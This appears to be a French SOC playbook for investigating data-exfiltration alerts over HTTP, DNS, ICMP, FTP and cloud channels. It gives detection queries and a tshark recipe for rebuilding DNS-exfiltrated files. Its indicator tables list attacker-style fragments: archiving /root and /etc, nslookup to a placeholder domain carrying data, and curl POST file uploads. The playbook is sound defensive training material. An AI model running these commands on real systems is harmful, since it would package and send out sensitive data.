# Playbook 18 — Exfiltration de données

L'alerte signale un **transfert de données suspect vers l'extérieur** : gros volume sortant, upload vers un domaine inconnu, requêtes DNS anormalement longues (*tunneling*), paquets ICMP trop gros. L'exfiltration est souvent l'**objectif final** de l'attaque et la **dernière occasion** de l'arrêter.

| Élément | Valeur |
|:--|:--|
| **Exemples d'alertes** | « Large outbound transfer », « DNS tunneling suspected », « Long DNS query names », « ICMP large payload », « Upload to cloud storage » |
| **Sources** | Proxy, pare-feu / NetFlow, DNS, Zeek, PCAP, Sysmon **1 / 3 / 11 / 22**, auditd, logs cloud |
| **MITRE ATT&CK** | T1041 (via le C2), T1048 (protocole alternatif), T1048.003 (DNS / ICMP), T1567 (service web), T1560 (archivage) |
| **Gravité par défaut** | **High** |

---

## Étape 1 — Identifier le canal

| Canal | Indicateurs | Filtre / requête |
|:--|:--|:--|
| **HTTP / HTTPS** | Gros **POST**, uploads répétés, domaine inconnu | Wireshark `http.request.method == "POST"` ; proxy : `stats sum(bytes_out) by src_ip, dest` |
| **DNS** | Nombreuses requêtes vers **un seul domaine**, **sous-domaines longs** en hex / Base64, types **TXT** | Wireshark `dns.qry.name.len > 50 and !mdns` ; Zeek `_path=="dns" \| count() by query` |
| **ICMP** | Echo Requests nombreux et **volumineux** vers une même IP | Wireshark `icmp.type == 8 and data.len > 64` |
| **FTP / SCP** | Commandes `STOR`, transferts vers une IP externe | Wireshark `ftp.request.command == "STOR"` ; auditd `ausearch -i -x scp` |
| **Cloud** | `rclone`, `awscli`, upload vers Drive / Dropbox / S3 | Sysmon 1 `CommandLine="*rclone*"`, logs cloud |

---

## Étape 2 — Quantifier

```spl
index=* src_ip=<machine>
| stats sum(bytes_out) as sortant, count by dest_ip, dest_port
| eval Mo=round(sortant/1024/1024, 2)
| sort - sortant
```

| Constat | Interprétation |
|:--|:--|
| Volume sortant **très supérieur** à la baseline de la machine | Exfiltration probable |
| Transfert vers un hébergeur ou un domaine récent | Destination contrôlée par l'attaquant |
| Envois **réguliers** de petite taille | Exfiltration **lente** pour passer sous les seuils |
| Heure inhabituelle (nuit, week-end) | Activité non humaine ou discrète |

---

## Étape 3 — Retrouver les données préparées (staging)

Avant d'exfiltrer, l'attaquant **rassemble** et **compresse** :

| Trace | Exemple |
|:--|:--|
| Archives créées | `.zip`, `.7z`, `.rar`, `tar czf dump.tar.gz /root /etc/` |
| Encodage | `xxd`, `base64`, `certutil -encode` |
| Lecture massive de fichiers | Sysmon / auditd : accès en rafale à des dossiers sensibles |
| Outil d'envoi | `nslookup <data>.domaine.xyz`, `curl -X POST -F file=@…`, `scp`, `rclone` |

```spl
index=* host=<machine> EventCode=11 (TargetFilename="*.zip" OR TargetFilename="*.7z" OR TargetFilename="*.rar" OR TargetFilename="*.tar*")
| table _time, Image, TargetFilename
```

---

## Étape 4 — Reconstituer ce qui est sorti (si possible)

Exemple pour une exfiltration DNS en hexadécimal :

```bash
tshark -r capture.pcapng -Y "dns && ip.dst == <IP_C2>" -T fields -e dns.qry.name | awk '!seen[$0]++' > exfil.txt
grep '\.domaine\.xyz$' exfil.txt | cut -d'.' -f1 | tr -d '\n' | xxd -r -p > fichier_vole.bin
file fichier_vole.bin
```

Le **type** du fichier reconstitué (archive, base de données, coffre KeePass) indique la **gravité**.

---

## Étape 5 — Identifier le processus et l'origine

Sysmon **3** / **22** sur la destination → **ProcessId** → Event **1** (parent, utilisateur). Puis remonter : comment l'attaquant est-il arrivé là (phishing, web shell, compte volé) ?

---

## Vrai ou faux positif ?

| True Positive si… | False Positive si… |
|:--|:--|
| Données sensibles compressées puis envoyées vers un domaine inconnu | **Sauvegarde** légitime vers un fournisseur cloud de l'entreprise |
| Sous-domaines DNS encodés vers un domaine unique | Requêtes longues d'un service connu (CDN, antivirus, télémétrie) |
| Outil d'envoi lancé par un processus malveillant | Synchronisation OneDrive / SharePoint de l'utilisateur |

---

## Les IOC à relever

Machine source, destination (IP, domaine), canal et port, **volume** et période, fichiers / archives concernés, processus responsable, nature des données.

---

## Escalader

**Escalade immédiate** : bloquer la destination, isoler la machine, et prévenir le L2 que des données ont pu sortir (impact **juridique** possible : données personnelles, clients). Préciser ce qui est **prouvé** et ce qui est **supposé**.

---

## Vu dans les exercices

| Exercice | Ce qu'on y a vu |
|:--|:--|
| [Boogeyman 1](../03-Exercices/03-Boogeyman1/03-Network_Traffic_Analysis.md) | Coffre **KeePass** encodé en hex et exfiltré par **sous-domaines DNS** avec `nslookup`, reconstitué avec `tshark` + `xxd` |
| [Warzone 1](../03-Exercices/06-Warzone1/02-Conclusion.md) | Envoi du domaine, du poste et de l'utilisateur dans un paramètre d'URL (`?data=…`) |

---

> [!TIP]
> **À retenir**
> - Exfiltration = **collecte → staging (archive, encodage) → transport → C2**.
> - Indicateurs : **gros volume sortant**, **sous-domaines DNS longs**, **gros POST**, **ICMP volumineux**.
> - Quantifier, retrouver l'**archive**, identifier le **processus**, et dire clairement **quelles données** sont sorties.
